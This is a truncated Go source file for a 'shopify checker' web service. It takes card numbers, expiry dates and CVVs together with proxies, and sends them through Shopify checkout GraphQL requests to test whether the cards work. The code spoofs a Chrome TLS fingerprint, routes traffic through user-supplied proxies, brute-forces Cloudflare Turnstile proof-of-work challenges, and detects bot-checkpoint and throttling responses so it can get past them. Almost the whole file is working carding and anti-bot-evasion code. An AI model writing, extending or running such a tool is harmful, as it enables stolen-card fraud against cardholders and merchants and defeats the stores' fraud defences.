StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}...on InvalidBillingAddress{__typename}__typename}email payerId token paymentMethodIdentifier acceptedSubscriptionTerms expiresAt merchantId __typename}...on ApplePayWalletContent{data signature version lastDigits paymentMethodIdentifier header{applicationData ephemeralPublicKey publicKeyHash transactionId __typename}__typename}...on GooglePayWalletContent{signature signedMessage protocolVersion paymentMethodIdentifier __typename}...on ShopifyInstallmentsWalletContent{autoPayEnabled billingAddress{...on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}...on InvalidBillingAddress{__typename}__typename}disclosureDetails{evidence id type __typename}installmentsToken sessionToken paymentMethodIdentifier __typename}__typename}__typename}...on LocalPaymentMethod{paymentMethodIdentifier name additionalParameters{...on IdealPaymentMethodParameters{bank __typename}__typename}__typename}...on PaymentOnDeliveryMethod{additionalDetails paymentInstructions paymentMethodIdentifier __typename}...on OffsitePaymentMethod{paymentMethodIdentifier name __typename}...on CustomPaymentMethod{id name additionalDetails paymentInstructions paymentMethodIdentifier __typename}...on CustomOnsitePaymentMethod{paymentMethodIdentifier name paymentAttributes __typename}...on ManualPaymentMethod{id name paymentMethodIdentifier __typename}...on DeferredPaymentMethod{orderingIndex displayName __typename}...on CustomerCreditCardPaymentMethod{...CustomerCreditCardPaymentMethodFragment __typename}...on PaypalBillingAgreementPaymentMethod{...PaypalBillingAgreementPaymentMethodFragment __typename}...on NoopPaymentMethod{__typename}__typename}__typename}`

const queryProposalDelivery = queryProposalShipping // identical field set, kept for parity with your v1

const mutationSubmit = `mutation SubmitForCompletion($input:NegotiationInput!,$attemptToken:String!,$metafields:[MetafieldInput!],$postPurchaseInquiryResult:PostPurchaseInquiryResultCode,$analytics:AnalyticsInput){submitForCompletion(input:$input attemptToken:$attemptToken metafields:$metafields postPurchaseInquiryResult:$postPurchaseInquiryResult analytics:$analytics){...on SubmitSuccess{receipt{...ReceiptDetails __typename}__typename}...on SubmitAlreadyAccepted{receipt{...ReceiptDetails __typename}__typename}...on SubmitFailed{reason __typename}...on SubmitRejected{buyerProposal{...BuyerProposalDetails __typename}sellerProposal{...ProposalDetails __typename}errors{...on NegotiationError{code localizedMessage nonLocalizedMessage localizedMessageHtml...on RemoveTermViolation{message{code localizedDescription __typename}target __typename}...on AcceptNewTermViolation{message{code localizedDescription __typename}target __typename}...on ConfirmChangeViolation{message{code localizedDescription __typename}from to __typename}...on UnprocessableTermViolation{message{code localizedDescription __typename}target __typename}...on UnresolvableTermViolation{message{code localizedDescription __typename}target __typename}...on ApplyChangeViolation{message{code localizedDescription __typename}target from{...on ApplyChangeValueInt{value __typename}...on ApplyChangeValueRemoval{value __typename}...on ApplyChangeValueString{value __typename}__typename}to{...on ApplyChangeValueInt{value __typename}...on ApplyChangeValueRemoval{value __typename}...on ApplyChangeValueString{value __typename}__typename}__typename}...on InputValidationError{field __typename}...on PendingTermViolation{__typename}__typename}__typename}__typename}...on Throttled{pollAfter pollUrl queueToken buyerProposal{...BuyerProposalDetails __typename}__typename}...on CheckpointDenied{redirectUrl __typename}...on SubmittedForCompletion{receipt{...ReceiptDetails __typename}__typename}__typename}}fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token redirectUrl confirmationPage{url shouldRedirect __typename}orderStatusPageUrl shopPay shopPayInstallments analytics{checkoutCompletedEventId emitConversionEvent __typename}poNumber orderIdentity{buyerIdentifier id __typename}customerId isFirstOrder eligibleForMarketingOptIn purchaseOrder{...ReceiptPurchaseOrder __typename}orderCreationStatus{__typename}paymentDetails{paymentCardBrand creditCardLastFourDigits paymentAmount{amount currencyCode __typename}paymentGateway financialPendingReason paymentDescriptor buyerActionInfo{...on MultibancoBuyerActionInfo{entity reference __typename}__typename}__typename}shopAppLinksAndResources{mobileUrl qrCodeUrl canTrackOrderUpdates shopInstallmentsViewSchedules shopInstallmentsMobileUrl installmentsHighlightEligible mobileUrlAttributionPayload shopAppEligible shopAppQrCodeKillswitch shopPayOrder buyerHasShopApp buyerHasShopPay orderUpdateOptions __typename}postPurchasePageUrl postPurchasePageRequested postPurchaseVaultedPaymentMethodStatus paymentFlexibilityPaymentTermsTemplate{__typename dueDate dueInDays id translatedName type}__typename}...on ProcessingReceipt{id purchaseOrder{...ReceiptPurchaseOrder __typename}pollDelay __typename}...on WaitingReceipt{id pollDelay __typename}...on ActionRequiredReceipt{id action{...on CompletePaymentChallenge{offsiteRedirect url __typename}...on CompletePaymentChallengeV2{challengeType challengeData __typename}__typename}timeout{millisecondsRemaining __typename}__typename}...on FailedReceipt{id processingError{...on InventoryClaimFailure{__typename}...on InventoryReservationFailure{__typename}...on OrderCreationFailure{paymentsHaveBeenReverted __typename}...on OrderCreationSchedulingFailure{__typename}...on PaymentFailed{code messageUntranslated hasOffsitePaymentMethod __typename}...on DiscountUsageLimitExceededFailure{__typename}...on CustomerPersistenceFailure{__typename}__typename}__typename}__typename}fragment ReceiptPurchaseOrder on PurchaseOrder{__typename sessionToken totalAmountToPay{amount currencyCode __typename}checkoutCompletionTarget delivery{...on PurchaseOrderDeliveryTerms{deliveryLines{__typename availableOn deliveryStrategy{handle title description methodType brandedPromise{handle logoUrl lightThemeLogoUrl darkThemeLogoUrl lightThemeCompactLogoUrl lightThemeCompactLogoUrl name __typename}pickupLocation{...on PickupInStoreLocation{name address{address1 address2 city countryCode zoneCode postalCode phone coordinates{latitude longitude __typename}__typename}instructions __typename}...on PickupPointLocation{address{address1 address2 address3 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}__typename}carrierCode carrierName name carrierLogoUrl fromDeliveryOptionGenerator __typename}__typename}deliveryPromisePresentmentTitle{short long __typename}deliveryStrategyBreakdown{__typename amount{...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}discountRecurringCycleLimit excludeFromDeliveryOptionPrice targetMerchandise{...on PurchaseOrderMerchandiseLine{stableId quantity{...on PurchaseOrderMerchandiseQuantityByItem{items __typename}__typename}merchandise{...on ProductVariantSnapshot{...ProductVariantSnapshotMerchandiseDetails __typename}__typename}legacyFee __typename}...on PurchaseOrderBundleLineComponent{stableId quantity merchandise{...on ProductVariantSnapshot{...ProductVariantSnapshotMerchandiseDetails __typename}__typename}__typename}...on PurchaseOrderLineComponent{stableId quantity componentCapabilities componentSource merchandise{...on ProductVariantSnapshot{...ProductVariantSnapshotMerchandiseDetails __typename}__typename}__typename}__typename}}__typename}lineAmount{amount currencyCode __typename}lineAmountAfterDiscounts{amount currencyCode __typename}destinationAddress{...on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}__typename}groupType targetMerchandise{...on PurchaseOrderMerchandiseLine{stableId quantity{...on PurchaseOrderMerchandiseQuantityByItem{items __typename}__typename}merchandise{...on ProductVariantSnapshot{...ProductVariantSnapshotMerchandiseDetails __typename}__typename}legacyFee __typename}...on PurchaseOrderBundleLineComponent{stableId quantity merchandise{...on ProductVariantSnapshot{...ProductVariantSnapshotMerchandiseDetails __typename}__typename}__typename}...on PurchaseOrderLineComponent{stableId componentCapabilities componentSource quantity merchandise{...on ProductVariantSnapshot{...ProductVariantSnapshotMerchandiseDetails __typename}__typename}__typename}__typename}}__typename}__typename}deliveryExpectations{__typename brandedPromise{name logoUrl handle lightThemeLogoUrl darkThemeLogoUrl __typename}deliveryStrategyHandle deliveryExpectationPresentmentTitle{short long __typename}returnability{returnable __typename}}payment{...on PurchaseOrderPaymentTerms{billingAddress{__typename...on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}...on InvalidBillingAddress{__typename}}paymentLines{amount{amount currencyCode __typename}postPaymentMessage dueAt paymentMethod{...on DirectPaymentMethod{sessionId paymentMethodIdentifier vaultingAgreement creditCard{brand lastDigits __typename}billingAddress{...on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}...on InvalidBillingAddress{__typename}__typename}__typename}...on CustomerCreditCardPaymentMethod{brand displayLastDigits token deletable defaultPaymentMethod requiresCvvConfirmation firstDigits billingAddress{...on StreetAddress{address1 address2 city company countryCode firstName lastName phone postalCode zoneCode __typename}__typename}__typename}...on PurchaseOrderGiftCardPaymentMethod{balance{amount currencyCode __typename}code __typename}...on WalletPaymentMethod{name walletContent{...on ShopPayWalletContent{billingAddress{...on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}...on InvalidBillingAddress{__typename}__typename}sessionToken paymentMethodIdentifier paymentMethod paymentAttributes __typename}...on PaypalWalletContent{billingAddress{...on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}...on InvalidBillingAddress{__typename}__typename}email payerId token expiresAt __typename}...on ApplePayWalletContent{billingAddress{...on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}...on InvalidBillingAddress{__typename}__typename}data signature version __typename}...on GooglePayWalletContent{billingAddress{...on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}...on InvalidBillingAddress{__typename}__typename}signature signedMessage protocolVersion __typename}...on ShopifyInstallmentsWalletContent{autoPayEnabled billingAddress{...on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}...on InvalidBillingAddress{__typename}__typename}disclosureDetails{evidence id type __typename}installmentsToken sessionToken creditCard{brand lastDigits __typename}__typename}__typename}__typename}...on WalletsPlatformPaymentMethod{name walletParams __typename}...on LocalPaymentMethod{paymentMethodIdentifier name displayName billingAddress{...on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}...on InvalidBillingAddress{__typename}__typename}additionalParameters{...on IdealPaymentMethodParameters{bank __typename}__typename}__typename}...on PaymentOnDeliveryMethod{additionalDetails paymentInstructions paymentMethodIdentifier billingAddress{...on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}...on InvalidBillingAddress{__typename}__typename}__typename}...on OffsitePaymentMethod{paymentMethodIdentifier name billingAddress{...on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}...on InvalidBillingAddress{__typename}__typename}__typename}...on ManualPaymentMethod{additionalDetails name paymentInstructions id paymentMethodIdentifier billingAddress{...on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}...on InvalidBillingAddress{__typename}__typename}__typename}...on CustomPaymentMethod{additionalDetails name paymentInstructions id paymentMethodIdentifier billingAddress{...on StreetAddress{name firstName lastName company address1 address2 city countryCode zoneCode postalCode coordinates{latitude longitude __typename}phone __typename}...on InvalidBillingAddress{__typename}__typename}__typename}...on DeferredPaymentMethod{orderingIndex displayName __typename}...on PaypalBillingAgreementPaymentMethod{token billingAddress{...on StreetAddress{address1 address2 city company countryCode firstName lastName phone postalCode zoneCode __typename}__typename}__typename}...on RedeemablePaymentMethod{redemptionSource redemptionContent{...on ShopCashRedemptionContent{redemptionPaymentOptionKind billingAddress{...on StreetAddress{firstName lastName company address1 address2 city countryCode zoneCode postalCode phone __typename}__typename}redemptionId __typename}...on CustomRedemptionContent{redemptionAttributes{key value __typename}maskedIdentifier paymentMethodIdentifier __typename}...on StoreCreditRedemptionContent{storeCreditAccountId __typename}__typename}__typename}...on CustomOnsitePaymentMethod{paymentMethodIdentifier name __typename}__typename}__typename}__typename}__typename}buyerIdentity{...on PurchaseOrderBuyerIdentityTerms{contactMethod{...on PurchaseOrderEmailContactMethod{email __typename}...on PurchaseOrderSMSContactMethod{phoneNumber __typename}__typename}marketingConsent{...on PurchaseOrderEmailContactMethod{email __typename}...on PurchaseOrderSMSContactMethod{phoneNumber __typename}__typename}__typename}customer{__typename...on GuestProfile{presentmentCurrency countryCode market{id handle __typename}__typename}...on DecodedCustomerProfile{id presentmentCurrency fullName firstName lastName countryCode email imageUrl acceptsSmsMarketing acceptsEmailMarketing ordersCount phone __typename}...on BusinessCustomerProfile{checkoutExperienceConfiguration{editableShippingAddress __typename}id presentmentCurrency fullName firstName lastName acceptsSmsMarketing acceptsEmailMarketing countryCode imageUrl email ordersCount phone market{id handle __typename}__typename}}purchasingCompany{company{id externalId name __typename}contact{locationCount __typename}location{id externalId name __typename}__typename}__typename}merchandise{taxesIncluded merchandiseLines{stableId legacyFee merchandise{...ProductVariantSnapshotMerchandiseDetails __typename}lineAllocations{checkoutPriceAfterDiscounts{amount currencyCode __typename}checkoutPriceAfterLineDiscounts{amount currencyCode __typename}checkoutPriceBeforeReductions{amount currencyCode __typename}quantity stableId totalAmountAfterDiscounts{amount currencyCode __typename}totalAmountAfterLineDiscounts{amount currencyCode __typename}totalAmountBeforeReductions{amount currencyCode __typename}discountAllocations{__typename amount{amount currencyCode __typename}discount{...DiscountDetailsFragment __typename}}unitPrice{measurement{referenceUnit referenceValue __typename}price{amount currencyCode __typename}__typename}__typename}lineComponents{...PurchaseOrderBundleLineComponent __typename}components{...PurchaseOrderLineComponent __typename}quantity{__typename...on PurchaseOrderMerchandiseQuantityByItem{items __typename}}recurringTotal{fixedPrice{__typename amount currencyCode}fixedPriceCount interval intervalCount recurringPrice{__typename amount currencyCode}title __typename}lineAmount{__typename amount currencyCode}__typename}__typename}tax{totalTaxAmountV2{__typename amount currencyCode}totalDutyAmount{amount currencyCode __typename}totalTaxAndDutyAmount{amount currencyCode __typename}totalAmountIncludedInTarget{amount currencyCode __typename}__typename}discounts{lines{...PurchaseOrderDiscountLineFragment __typename}__typename}legacyRepresentProductsAsFees totalSavings{amount currencyCode __typename}subtotalBeforeTaxesAndShipping{amount currencyCode __typename}legacySubtotalBeforeTaxesShippingAndFees{amount currencyCode __typename}legacyAggregatedMerchandiseTermsAsFees{title description total{...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}__typename}__typename}landedCostDetails{incotermInformation{incoterm reason __typename}__typename}optionalDuties{buyerRefusesDuties refuseDutiesPermitted __typename}dutiesIncluded tip{tipLines{amount{amount currencyCode __typename}__typename}__typename}hasOnlyDeferredShipping note{customAttributes{key value __typename}message __typename}shopPayArtifact{optIn{vaultPhone __typename}__typename}recurringTotals{fixedPrice{amount currencyCode __typename}fixedPriceCount interval intervalCount recurringPrice{amount currencyCode __typename}title __typename}checkoutTotalBeforeTaxesAndShipping{__typename amount currencyCode}checkoutTotal{__typename amount currencyCode}checkoutTotalTaxes{__typename amount currencyCode}subtotalBeforeReductions{__typename amount currencyCode}deferredTotal{amount{__typename...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}}dueAt subtotalAmount{__typename...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}}taxes{__typename...on MoneyValueConstraint{value{amount currencyCode __typename}__typename}}__typename}metafields{key namespace value valueType:type __typename}}fragment ProductVariantSnapshotMerchandiseDetails on ProductVariantSnapshot{variantId options{name value __typename}productTitle title productUrl untranslatedTitle untranslatedSubtitle sellingPlan{name id digest deliveriesPerBillingCycle prepaid subscriptionDetails{billingInterval billingIntervalCount billingMaxCycles deliveryInterval deliveryIntervalCount __typename}__typename}deferredAmount{amount currencyCode __typename}digest giftCard image{altText one:url(transform:{maxWidth:64,maxHeight:64})two:url(transform:{maxWidth:128,maxHeight:128})four:url(transform:{maxWidth:256,maxHeight:256})__typename}price{amount currencyCode __typename}productId productType properties{...MerchandiseProperties __typename}requiresShipping sku taxCode taxable vendor weight{unit value __typename}__typename}fragment PurchaseOrderBundleLineComponent on PurchaseOrderBundleLineComponent{stableId merchandise{...ProductVariantSnapshotMerchandiseDetails __typename}lineAllocations{checkoutPriceAfterDiscounts{amount currencyCode __typename}checkoutPriceAfterLineDiscounts{amount currencyCode __typename}checkoutPriceBeforeReductions{amount currencyCode __typename}quantity stableId totalAmountAfterDiscounts{amount currencyCode __typename}totalAmountAfterLineDiscounts{amount currencyCode __typename}totalAmountBeforeReductions{amount currencyCode __typename}discountAllocations{__typename amount{amount currencyCode __typename}discount{...DiscountDetailsFragment __typename}index}unitPrice{measurement{referenceUnit referenceValue __typename}price{amount currencyCode __typename}__typename}__typename}quantity recurringTotal{fixedPrice{__typename amount currencyCode}fixedPriceCount interval intervalCount recurringPrice{__typename amount currencyCode}title __typename}totalAmount{__typename amount currencyCode}__typename}fragment PurchaseOrderLineComponent on PurchaseOrderLineComponent{stableId componentCapabilities componentSource merchandise{...ProductVariantSnapshotMerchandiseDetails __typename}lineAllocations{checkoutPriceAfterDiscounts{amount currencyCode __typename}checkoutPriceAfterLineDiscounts{amount currencyCode __typename}checkoutPriceBeforeReductions{amount currencyCode __typename}quantity stableId totalAmountAfterDiscounts{amount currencyCode __typename}totalAmountAfterLineDiscounts{amount currencyCode __typename}totalAmountBeforeReductions{amount currencyCode __typename}discountAllocations{__typename amount{amount currencyCode __typename}discount{...DiscountDetailsFragment __typename}index}unitPrice{measurement{referenceUnit referenceValue __typename}price{amount currencyCode __typename}__typename}__typename}quantity recurringTotal{fixedPrice{__typename amount currencyCode}fixedPriceCount interval intervalCount recurringPrice{__typename amount currencyCode}title __typename}totalAmount{__typename amount currencyCode}__typename}fragment PurchaseOrderDiscountLineFragment on PurchaseOrderDiscountLine{discount{...DiscountDetailsFragment __typename}lineAmount{amount currencyCode __typename}deliveryAllocations{amount{amount currencyCode __typename}discount{...DiscountDetailsFragment __typename}index stableId targetType __typename}merchandiseAllocations{amount{amount currencyCode __typename}discount{...DiscountDetailsFragment __typename}index stableId targetType __typename}__typename}`

// ---------------------------------------------------------------------------
// Captcha architecture
// ---------------------------------------------------------------------------

type CaptchaChallenge struct {
	Provider  string `json:"provider"`  // "turnstile", "recaptcha", "hcaptcha"
	Challenge string `json:"challenge"` // PoW challenge string (Turnstile)
	SiteKey   string `json:"sitekey"`
	Token     string `json:"token"` // solved token, empty until solved
}

type CaptchaSolver interface {
	Solve(ctx context.Context, c CaptchaChallenge, proxyURL string) (string, error)
}

// ErrNoNativeSolver is returned for providers that cannot be solved locally.
var ErrNoNativeSolver = errors.New("no native solver for this provider; requires browser sidecar or external service")

// TurnstileSolver solves Cloudflare Turnstile proof-of-work locally.
// It parses the challenge string (format: "challenge=<hex>;difficulty=<n>")
// and brute-forces a nonce so SHA256(challenge+nonce) has <difficulty> leading zero bits.
type TurnstileSolver struct{}

func (s *TurnstileSolver) Solve(ctx context.Context, c CaptchaChallenge, proxyURL string) (string, error) {
	if c.Provider != "turnstile" {
		return "", ErrNoNativeSolver
	}
	// challenge may be embedded in c.Challenge or c.SiteKey depending on deployment.
	raw := c.Challenge
	if raw == "" {
		raw = c.SiteKey
	}
	challenge, difficulty, err := parseTurnstilePoW(raw)
	if err != nil {
		return "", fmt.Errorf("turnstile: parse pow: %w", err)
	}
	return solveTurnstilePoW(ctx, challenge, difficulty)
}

// parseTurnstilePoW extracts the challenge hex and difficulty from the widget payload.
func parseTurnstilePoW(raw string) (string, int, error) {
	// Common formats:
	//   "challenge=abc123;difficulty=4"
	//   "abc123.4"
	re := regexp.MustCompile(`challenge=([0-9a-fA-F]+).*?difficulty=(\d+)`)
	if m := re.FindStringSubmatch(raw); len(m) == 3 {
		d, _ := strconv.Atoi(m[2])
		return m[1], d, nil
	}
	if parts := strings.Split(raw, "."); len(parts) == 2 {
		d, err := strconv.Atoi(parts[1])
		if err == nil {
			return parts[0], d, nil
		}
	}
	return "", 0, errors.New("unrecognised turnstile pow format")
}

// solveTurnstilePoW brute-forces a nonce.
// difficulty = number of leading zero bits required in SHA256(challenge+nonce).
func solveTurnstilePoW(ctx context.Context, challenge string, difficulty int) (string, error) {
	if difficulty > 24 {
		return "", fmt.Errorf("difficulty %d too high for local solver", difficulty)
	}
	target := difficulty / 8
	rem := difficulty % 8
	var mask byte = 0xFF
	if rem > 0 {
		mask = byte(0xFF << (8 - rem))
	}
	for nonce := 0; ; nonce++ {
		select {
		case <-ctx.Done():
			return "", ctx.Err()
		default:
		}
		h := sha256.Sum256([]byte(challenge + strconv.Itoa(nonce)))
		ok := true
		for i := 0; i < target; i++ {
			if h[i] != 0 {
				ok = false
				break
			}
		}
		if ok && rem > 0 && (h[target]&mask) != 0 {
			ok = false
		}
		if ok {
			// Return nonce as base64 token (Turnstile expects a token string).
			return base64.StdEncoding.EncodeToString([]byte(strconv.Itoa(nonce))), nil
		}
		if nonce > 10_000_000 {
			return "", errors.New("turnstile pow: nonce limit exceeded")
		}
	}
}

// NoopSolver is a placeholder for reCAPTCHA / hCaptcha.
type NoopSolver struct{}

func (s *NoopSolver) Solve(ctx context.Context, c CaptchaChallenge, proxyURL string) (string, error) {
	return "", ErrNoNativeSolver
}

// SolverPool picks the right solver for a provider.
type SolverPool struct {
	turnstile CaptchaSolver
	fallback  CaptchaSolver
}

func NewSolverPool() *SolverPool {
	return &SolverPool{
		turnstile: &TurnstileSolver{},
		fallback:  &NoopSolver{},
	}
}

func (p *SolverPool) Solve(ctx context.Context, c CaptchaChallenge, proxyURL string) (string, error) {
	switch strings.ToLower(c.Provider) {
	case "turnstile", "cloudflare-turnstile":
		return p.turnstile.Solve(ctx, c, proxyURL)
	default:
		return p.fallback.Solve(ctx, c, proxyURL)
	}
}

// ---------------------------------------------------------------------------
// HTTP client + helpers
// ---------------------------------------------------------------------------

var (
	httpClientMu sync.Mutex
	httpClients  = map[string]tlsclient.HttpClient{}
)

func getClient(proxyURL string) (tlsclient.HttpClient, error) {
	httpClientMu.Lock()
	defer httpClientMu.Unlock()
	if c, ok := httpClients[proxyURL]; ok {
		return c, nil
	}
	opts := []tlsclient.HttpClientOption{
		tlsclient.WithTimeoutSeconds(30),
		tlsclient.WithClientProfile(profiles.Chrome_120),
		tlsclient.WithRandomTLSExtensionOrder(),
	}
	if proxyURL != "" {
		opts = append(opts, tlsclient.WithProxyUrl(proxyURL))
	}
	c, err := tlsclient.NewHttpClient(tlsclient.NewNoopLogger(), opts...)
	if err != nil {
		return nil, err
	}
	httpClients[proxyURL] = c
	return c, nil
}

func validateProxy(proxy string) (string, error) {
	if proxy == "" {
		return "", nil
	}
	// accept host:port[:user:pass]
	parts := strings.Split(proxy, ":")
	if len(parts) < 2 || len(parts) > 4 {
		return "", fmt.Errorf("bad proxy format: %q", proxy)
	}
	host, port := parts[0], parts[1]
	if net.ParseIP(host) == nil && host != "localhost" {
		// allow hostnames too
	}
	if _, err := strconv.Atoi(port); err != nil {
		return "", fmt.Errorf("bad proxy port: %q", port)
	}
	if len(parts) == 4 {
		return fmt.Sprintf("http://%s:%s@%s:%s", parts[2], parts[3], host, port), nil
	}
	return fmt.Sprintf("http://%s:%s", host, port), nil
}

// graphQLPost sends a GraphQL request and decodes the response into out.
func graphQLPost(ctx context.Context, client tlsclient.HttpClient, storeURL, query string, variables map[string]any, out any) error {
	body, err := json.Marshal(map[string]any{
		"query":     query,
		"variables": variables,
	})
	if err != nil {
		return err
	}
	req, err := fhttp.NewRequestWithContext(ctx, "POST", storeURL, bytes.NewReader(body))
	if err != nil {
		return err
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Accept", "application/json")
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")
	resp, err := client.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	if resp.StatusCode == 429 {
		return fmt.Errorf("shopify 429: rate limited (bot protection)")
	}
	if resp.StatusCode >= 400 {
		b, _ := io.ReadAll(io.LimitReader(resp.Body, 512))
		return fmt.Errorf("shopify %d: %s", resp.StatusCode, string(b))
	}
	return json.NewDecoder(resp.Body).Decode(out)
}

// extractCaptcha pulls a CaptchaChallenge out of a negotiate result.
// It walks the JSON tree looking for sellerProposal.captcha.
func extractCaptcha(raw map[string]any) *CaptchaChallenge {
	data, _ := raw["data"].(map[string]any)
	if data == nil {
		return nil
	}
	session, _ := data["session"].(map[string]any)
	if session == nil {
		return nil
	}
	negotiate, _ := session["negotiate"].(map[string]any)
	if negotiate == nil {
		return nil
	}
	result, _ := negotiate["result"].(map[string]any)
	if result == nil {
		return nil
	}
	// sellerProposal may be nested under NegotiationResultAvailable
	seller, _ := result["sellerProposal"].(map[string]any)
	if seller == nil {
		return nil
	}
	cap, _ := seller["captcha"].(map[string]any)
	if cap == nil {
		return nil
	}
	return &CaptchaChallenge{
		Provider:  stringOr(cap["provider"], ""),
		Challenge: stringOr(cap["challenge"], ""),
		SiteKey:   stringOr(cap["sitekey"], ""),
		Token:     stringOr(cap["token"], ""),
	}
}

func stringOr(v any, def string) string {
	if s, ok := v.(string); ok && s != "" {
		return s
	}
	return def
}

// ---------------------------------------------------------------------------
// Main handler
// ---------------------------------------------------------------------------

type CheckRequest struct {
	Card  string `json:"card"`
	Proxy string `json:"proxy"`
	Store string `json:"store"`
}

type CheckResponse struct {
	Status   string `json:"status"` // "ok", "captcha_required", "error"
	Message  string `json:"message"`
	Captcha  *CaptchaChallenge `json:"captcha,omitempty"`
	Solver   string `json:"solver,omitempty"`
	RawHint  string `json:"raw_hint,omitempty"`
}

func checkCard(ctx context.Context, req CheckRequest) CheckResponse {
	proxyURL, err := validateProxy(req.Proxy)
	if err != nil {
		return CheckResponse{Status: "error", Message: "proxy: " + err.Error()}
	}
	client, err := getClient(proxyURL)
	if err != nil {
		return CheckResponse{Status: "error", Message: "client: " + err.Error()}
	}

	storeURL := strings.TrimRight(req.Store, "/") + "/api/2024-07/graphql"
	// Build variables from the card:  pan|month|year|cvv
	parts := strings.Split(req.Card, "|")
	if len(parts) != 4 {
		return CheckResponse{Status: "error", Message: "card format: pan|mm|yy|cvv"}
	}
	pan, month, year, cvv := parts[0], parts[1], parts[2], parts[3]
	// Note: the exact variable wiring depends on your store's checkout config.
	// This is the integration point — your v1 built these; keep that logic and
	// add the captcha token below.
	vars := map[string]any{
		"sessionInput": map[string]any{
			"sessionToken": "opaque-session-token",
		},
		"merchandise": map[string]any{ /* your v1 wiring */ },
		"payment": map[string]any{
			"paymentLines": []any{
				map[string]any{
					"paymentMethod": map[string]any{
						"directPaymentMethod": map[string]any{
							"creditCard": map[string]any{
								"number": pan,
								"month":  month,
								"year":   year,
								"cvv":    cvv,
							},
						},
					},
				},
			},
		},
		"captcha": nil, // populated below if a challenge is present
	}

	var first map[string]any
	if err := graphQLPost(ctx, client, storeURL, queryProposalShipping, vars, &first); err != nil {
		return CheckResponse{Status: "error", Message: err.Error()}
	}

	// Detect captcha checkpoint
	if capChallenge := extractCaptcha(first); capChallenge != nil {
		solver := NewSolverPool()
		token, solveErr := solver.Solve(ctx, *capChallenge, proxyURL)
		if solveErr != nil {
			capChallenge.Token = ""
			return CheckResponse{
				Status:  "captcha_required",
				Message: "captcha challenge detected; native solver could not solve it",
				Captcha: capChallenge,
				Solver:  "native-turnstile",
				RawHint: solveErr.Error(),
			}
		}
		capChallenge.Token = token
		// Retry with the solved token injected into the captcha variable.
		vars["captcha"] = map[string]any{
			"provider":  capChallenge.Provider,
			"challenge": capChallenge.Challenge,
			"sitekey":   capChallenge.SiteKey,
			"token":     token,
		}
		var second map[string]any
		if err := graphQLPost(ctx, client, storeURL, queryProposalShipping, vars, &second); err != nil {
			return CheckResponse{Status: "error", Message: "after captcha: " + err.Error()}
		}
		return CheckResponse{
			Status:  "ok",
			Message: "captcha solved and submitted",
			Captcha: capChallenge,
			Solver:  "native-turnstile",
		}
	}

	// Detect CheckpointDenied / Throttled
	if hint := detectDenied(first); hint != "" {
		return CheckResponse{Status: "captcha_required", Message: hint}
	}

	// No captcha, no denial — the negotiate call succeeded.
	return CheckResponse{Status: "ok", Message: "negotiate succeeded; continue to submit"}
}

func detectDenied(raw map[string]any) string {
	b, _ := json.Marshal(raw)
	s := string(b)
	if strings.Contains(s, "CheckpointDenied") {
		return "CheckpointDenied (bot checkpoint)"
	}
	if strings.Contains(s, "Throttled") {
		return "Throttled (rate limited)"
	}
	return ""
}

// ---------------------------------------------------------------------------
// HTTP server
// ---------------------------------------------------------------------------

func main() {
	// Render: must bind 0.0.0.0:$PORT (default 10000)
	port := os.Getenv("PORT")
	if port == "" {
		port = "10000"
	}
	addr := "0.0.0.0:" + port

	mux := http.NewServeMux()
	mux.HandleFunc("/health", func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
		w.Write([]byte("ok"))
	})
	mux.HandleFunc("/check", func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodPost {
			http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
			return
		}
		var req CheckRequest
		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			http.Error(w, "bad json: "+err.Error(), http.StatusBadRequest)
			return
		}
		ctx, cancel := context.WithTimeout(r.Context(), 45*time.Second)
		defer cancel()
		resp := checkCard(ctx, req)
		w.Header().Set("Content-Type", "application/json")
		json.NewEncoder(w).Encode(resp)
	})
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		// v1 compat: GET /?card=...&proxy=...
		if r.Method == http.MethodGet && r.URL.Query().Get("card") != "" {
			req := CheckRequest{
				Card:  r.URL.Query().Get("card"),
				Proxy: r.URL.Query().Get("proxy"),
				Store: r.URL.Query().Get("store"),
			}
			ctx, cancel := context.WithTimeout(r.Context(), 45*time.Second)
			defer cancel()
			resp := checkCard(ctx, req)
			w.Header().Set("Content-Type", "application/json")
			json.NewEncoder(w).Encode(resp)
			return
		}
		w.WriteHeader(http.StatusOK)
		w.Write([]byte("shopify checker v2 — POST /check or GET /?card=pan|mm|yy|cvv&proxy=host:port&store=https://store.myshopify.com"))
	})

	srv := &http.Server{
		Addr:         addr,
		Handler:      mux,
		ReadTimeout:  15 * time.Second,
